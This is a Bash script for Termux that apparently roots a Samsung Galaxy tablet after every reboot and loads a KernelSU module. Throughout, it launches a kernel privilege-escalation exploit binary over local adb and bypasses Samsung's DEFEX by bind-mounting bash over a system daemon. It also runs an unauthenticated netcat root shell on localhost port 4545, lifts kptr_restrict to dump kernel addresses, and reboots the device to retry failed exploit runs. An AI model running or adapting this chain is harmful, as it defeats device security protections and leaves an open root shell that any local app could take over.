#!/data/data/com.termux/files/usr/bin/bash
# gta9p-ksu — loads KernelSU after a reboot, entirely on the device itself.
#
# Files in this directory:
#   gta9p-ksu.sh     this script (the only entry point)
#   umh-root         the exploit (CVE-2026-98260); copied to /data/local/tmp
#                    because only the shell domain may touch that path
#   kernelsu.ko      KernelSU v3.4.2 with the Samsung DEFEX patch (source)
#   patch-module.py  writes this boot's kallsyms addresses into the module
#   adbkey(.pub)     the key adbd accepts
#
# One log for everything: /data/local/tmp/samtimer/gta9p-ksu.log
set -u
D="$(cd "$(dirname "$0")" && pwd)"
R=/data/local/tmp/samtimer
LOG="$R/gta9p-ksu.log"
# Live log. Only the shell domain may write here, which is why the exploit and
# the root daemon use this path too. A symlink next to the script exposes it as
# ~/gta9p-ksu/gta9p-ksu.log; the runtime directory is chmod 755 and the log 644
# below, so Termux can read it without root.
PUBLOG="$D/gta9p-ksu.log"
ADB="$PREFIX/bin/adb"
export PATH="$PREFIX/bin:$PATH"
export ADB_VENDOR_KEYS="$D/adbkey"

READY=0
BUF=""
log() {
    local m="$(date +%H:%M:%S) $*"
    if [ "$READY" = 1 ]; then
        S "printf '%s\n' '$(printf '%s' "$m" | sed "s/'/'\\\\''/g")' >> $LOG"
    else
        BUF="$BUF$m
"
    fi
}
# Every adb call is bounded: a wedged connection must never hang the chain.
S() { timeout 25 "$ADB" -s 127.0.0.1:5555 shell "$1" 2>&1 | tr -d '\r'; }

# 0. Lock: never two chains at once. A second start (boot trigger plus a
#    manual run, or a repeat) stops here immediately, because two exploits
#    side by side is exactly what the kernel cannot handle.
LOCK="$PREFIX/tmp/gta9p-ksu.lock"
if ! mkdir "$LOCK" 2>/dev/null; then
    OTHER=$(cat "$LOCK/pid" 2>/dev/null || echo "")
    if [ -n "$OTHER" ] && kill -0 "$OTHER" 2>/dev/null; then
        echo "gta9p-ksu is already running (pid $OTHER)" >&2
        exit 0
    fi
    rm -rf "$LOCK"
    mkdir "$LOCK" 2>/dev/null || exit 0
fi
echo $$ >"$LOCK/pid"
trap 'rm -rf "$LOCK"' EXIT INT TERM

# 0a. Self-healing. A single exploit attempt can fail for reasons we do not
#     control (the worklist is busy, the physical base is off); when it parks
#     it holds a zombie, so a second attempt in the same boot is what panics
#     the kernel. The safe retry is a reboot: fresh kernel, fresh KASLR draw,
#     and the boot trigger runs this script again. adb's shell uid is allowed
#     to reboot, so this works without root. The counter lives in $PREFIX/tmp
#     (survives a reboot) and is cleared as soon as root is up.
CNT="$PREFIX/tmp/gta9p-ksu.boots"
MAXBOOTS=3
retry() {
    local why="$1"
    local n=$(( $(cat "$CNT" 2>/dev/null || echo 0) + 1 ))
    echo "$n" >"$CNT"
    if [ "$n" -lt "$MAXBOOTS" ]; then
        log "$why -- rebooting to retry ($n/$MAXBOOTS)"
        "$ADB" -s 127.0.0.1:5555 reboot >/dev/null 2>&1
        exit 0
    fi
    log "$why -- gave up after $n boots; reboot by hand when convenient"
    rm -f "$CNT"
    exit 1
}

# 0b. Exit fast if the module is already loaded. /proc/modules is world
#     readable, so this works without adb and without waiting. It is also the
#     most reliable "already done" flag: the kernel sets this line on load and
#     a reboot clears it by itself, with no marker file that could survive a
#     crash halfway through.
if grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    rm -f "$PREFIX/tmp/gta9p-ksu.boots"
    echo "kernelsu is already loaded, nothing to do"
    exit 0
fi

# 1. Wait until adbd is reachable. Wireless debugging is switched on at boot
#    by adbdboot (any app holding WRITE_SECURE_SETTINGS can do this); without
#    that switch adbd does not start after a reboot.
for i in $(seq 1 90); do
    "$ADB" start-server >/dev/null 2>&1
    if "$ADB" connect 127.0.0.1:5555 >/dev/null 2>&1 &&
       "$ADB" -s 127.0.0.1:5555 shell true >/dev/null 2>&1; then
        READY=1
        break
    fi
    [ "$i" = 90 ] && exit 1
    sleep 2
done

S "mkdir -p $R; rm -f $R/umh-root*.log $R/rootshd.log $R/umh-*.log; : > $LOG"
printf '%s' "$BUF" | sed '/^$/d' | while read -r l; do
    S "printf '%s\n' '$l' >> $LOG"
done
log "start: adbd reachable"

# Point ~/gta9p-ksu/gta9p-ksu.log at the live log and make it readable for
# root, so the whole run can be read from the directory the script lives in.
S "chmod 755 $R 2>/dev/null; chmod 644 $LOG 2>/dev/null"
ln -sfn "$LOG" "$PUBLOG" 2>/dev/null

# 2. Already loaded? Done.
if [ "$(S 'grep -c kernelsu /proc/modules')" != "0" ]; then
    log "kernelsu was already loaded"
    exit 0
fi

# 3. Write the root-daemon script. The exploit starts this script itself as
#    /data/local/tmp/samtimer/root-daemon.sh (that name is baked into the
#    exploit), so it is generated here instead of being kept as a loose file.
RDAEMON="$PREFIX/tmp/root-daemon.sh"
cat >"$RDAEMON" <<'SH'
#!/system/bin/sh
D=/data/local/tmp/samtimer
LOG=$D/rootd.log
PREFIX=/data/data/com.termux/files/usr
BASH=$PREFIX/bin/bash
SAFE=/system/bin/lmkd

echo "[rootd] start $(date) uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null)" >> "$LOG"
export PREFIX HOME=/data/data/com.termux/files/home \
       PATH="/system/bin:/system/xbin:$PREFIX/bin" \
       LD_LIBRARY_PATH="$PREFIX/lib" TERM=xterm-256color

# DEFEX kills uid-0 execs from /data; a system path is allowed. So bind
# Termux' bash over a sleeping system daemon.
SHELLPATH=/system/bin/sh
if [ -x "$BASH" ] && mount --bind "$BASH" "$SAFE" 2>>"$LOG"; then
    SHELLPATH=$SAFE
fi
chmod 666 "$LOG" 2>/dev/null
while true; do
    /system/bin/nc -l -s 127.0.0.1 -p 4545 "$SHELLPATH" -i 2>>"$LOG"
    sleep 1
done
SH
chmod 700 "$RDAEMON"

timeout 60 "$ADB" -s 127.0.0.1:5555 push "$D/umh-root" "$R/umh-root" >/dev/null 2>&1
timeout 60 "$ADB" -s 127.0.0.1:5555 push "$RDAEMON" "$R/root-daemon.sh" >/dev/null 2>&1
S "chmod 755 $R/umh-root $R/root-daemon.sh"

# 3b. Start and wait, with a retry loop. Two things went wrong here before:
#   * "adb shell cmd &" keeps the connection open as long as the process
#     lives; on failure this exploit parks itself instead of exiting, so the
#     chain hung forever. Hence a subshell with all fds detached.
#   * one attempt is too few: the exploit sometimes fails (worklist busy,
#     wrong physical base). A fresh process has clean state and often works.
#     Retrying is only safe if the previous one really stopped; holding on to
#     a parked process is not (that parking is what avoids the panic).
ATTEMPTS=3
# How long to wait for the root daemon before concluding it is not coming. A
# healthy run delivers in 8-15 s (measured); an exploit that parks says so
# itself on its own log line, which is checked below, so waiting the full
# minute only delays the reboot that fixes it.
WAIT_FRESH=30      # a freshly started exploit
WAIT_LEFTOVER=15   # an umh-root that was already running when we got here
LOGSZ=0
for attempt in $(seq 1 $ATTEMPTS); do
    if [ -n "$(S 'pidof umh-root')" ]; then
        log "attempt $attempt: exploit already running, waiting for it"
        DEADLINE=$WAIT_LEFTOVER
    else
        # Offset into the shared log, so an old park line from an earlier boot
        # can not trigger an immediate reboot.
        LOGSZ=$(S "wc -c < $LOG 2>/dev/null" | tr -dc '0-9')
        [ -n "$LOGSZ" ] || LOGSZ=0
        S "( cd $R && setsid ./umh-root umhpipe >>$LOG 2>&1 </dev/null & ) ; echo started"
        log "attempt $attempt: exploit started"
        DEADLINE=$WAIT_FRESH
    fi

    GOT=0
    i=0
    while [ "$i" -lt "$DEADLINE" ]; do
        sleep 2
        i=$((i + 2))
        if [ "$(S 'grep -c :11C1 /proc/net/tcp')" != "0" ]; then
            GOT=1
            log "root daemon listening after ${i}s (attempt $attempt)"
            break
        fi
        # The exploit parks instead of exiting when it can not win; it prints
        # that itself. React to it now instead of waiting out the deadline.
        if [ "$LOGSZ" != 0 ] &&
           [ "$(S "tail -c +$((LOGSZ + 1)) $LOG 2>/dev/null | grep -c 'parking without reap'")" != "0" ]; then
            log "exploit parked after ${i}s (own log line)"
            break
        fi
        # Stopped without a daemon? Then a new attempt makes sense.
        [ -z "$(S 'pidof umh-root')" ] && break
    done
    [ "$GOT" = 1 ] && break

    if [ -n "$(S 'pidof umh-root')" ]; then
        retry "exploit parked (worklist busy, zombie held)"
    fi
    log "attempt $attempt produced no root"
done

if [ "$GOT" != 1 ]; then
    retry "no root after $ATTEMPTS attempts"
fi

# 5. kallsyms with real addresses (kptr_restrict normally hides them).
S "timeout 45 sh -c \"printf 'echo 0 > /proc/sys/kernel/kptr_restrict; cat /proc/kallsyms\n' | nc -q 4 127.0.0.1 4545\" > $R/kallsyms.txt"
if [ ! -s "$R/kallsyms.txt" ]; then
    retry "kallsyms dump empty (root daemon died)"
fi

# 6. Patch the module with this boot's addresses (output in the tmp directory).
OUT="$PREFIX/tmp/kernelsu-patched.ko"
python "$D/patch-module.py" "$D/kernelsu.ko" "$R/kallsyms.txt" "$OUT" >"$PREFIX/tmp/patch.out" 2>&1
if [ ! -s "$OUT" ]; then
    log "patching failed: $(tail -2 "$PREFIX/tmp/patch.out" | tr '\n' ' ')"
    exit 1
fi
log "module patched: $(grep -o 'resolved: [0-9]*, missing: [0-9]*' "$PREFIX/tmp/patch.out" | head -1)"

# 7. Move the module to the runtime path and load it through the root daemon.
timeout 60 "$ADB" -s 127.0.0.1:5555 push "$OUT" "$R/kernelsu-patched.ko" >/dev/null 2>&1
APPID=$(S 'pm list packages -U | grep com.rifsxd.ksunext | cut -d: -f3' | tr -dc '0-9')
[ -n "$APPID" ] || APPID=10272
log "manager appid=$APPID"
S "printf 'insmod $R/kernelsu-patched.ko ksu_debug_manager_appid=$APPID\n' | timeout 30 nc -q 4 127.0.0.1 4545"

# 8. Verify.
sleep 2
if [ "$(S 'grep -c kernelsu /proc/modules')" != "0" ]; then
    log "kernelsu loaded; su: $(S 'su -c id')"
else
    log "kernelsu NOT loaded"
    exit 1
fi

# 9. Close SELinux again: the exploit sets it permissive (needed for the
#    tracefs and selinux writes); only after the module is loaded may it go
#    back to enforcing.
S 'su -c setenforce 1' >/dev/null 2>&1
rm -f "$CNT"
log "selinux=$(S 'getenforce')"

# 10. Append the logs of the sub-scripts to the same file: one log for all.
S "cat $R/umh-kdp.log $R/rootd.log >>$LOG 2>/dev/null; rm -f $R/umh-kdp.log $R/rootd.log"
